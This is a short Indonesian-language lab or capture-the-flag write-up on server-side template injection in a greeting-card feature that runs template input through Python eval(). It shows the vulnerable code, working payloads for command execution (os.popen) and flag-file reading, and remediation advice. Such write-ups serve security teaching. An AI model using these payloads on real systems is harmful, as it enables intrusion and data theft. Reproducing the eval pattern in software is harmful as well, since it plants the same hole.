# SSTI (Server-Side Template Injection)

Fitur "Kartu Ucapan Digital" memakai mesin template buatan sendiri yang
mengevaluasi sisipan `{{...}}` dengan `eval()`.

## Lokasi

- `/kartu?teks=`

## Kode Rentan

```python
hasil = re.sub(r"\{\{(.*?)\}\}", lambda m: str(eval(m.group(1))), teks)
```

Apa pun di antara `{{` dan `}}` dijalankan sebagai ekspresi Python di server.

## Payload

```
{{7*7}}                                          -> 49 (bukti template tereksekusi)
{{__import__("os").popen("id").read()}}          -> RCE
{{open("../../flag_discovery/flag_ssti.txt").read()}}   -> flag modul ini
```

Terverifikasi: `{{7*7}}` dirender menjadi `49` dan payload popen mengembalikan flag.

## Versi Aman

- Jangan pernah `eval()` input pengguna. Ini prinsip, bukan preferensi.
- Kalau butuh templating, pakai Jinja2 dengan sandbox (`jinja2.sandbox.SandboxedEnvironment`)
  dan tetap tanpa akses ke `__import__`
- Batasi fitur "sisipan" ke placeholder sederhana: `{nama}` diganti nilai variabel yang
  diketahui saja, tanpa evaluasi ekspresi
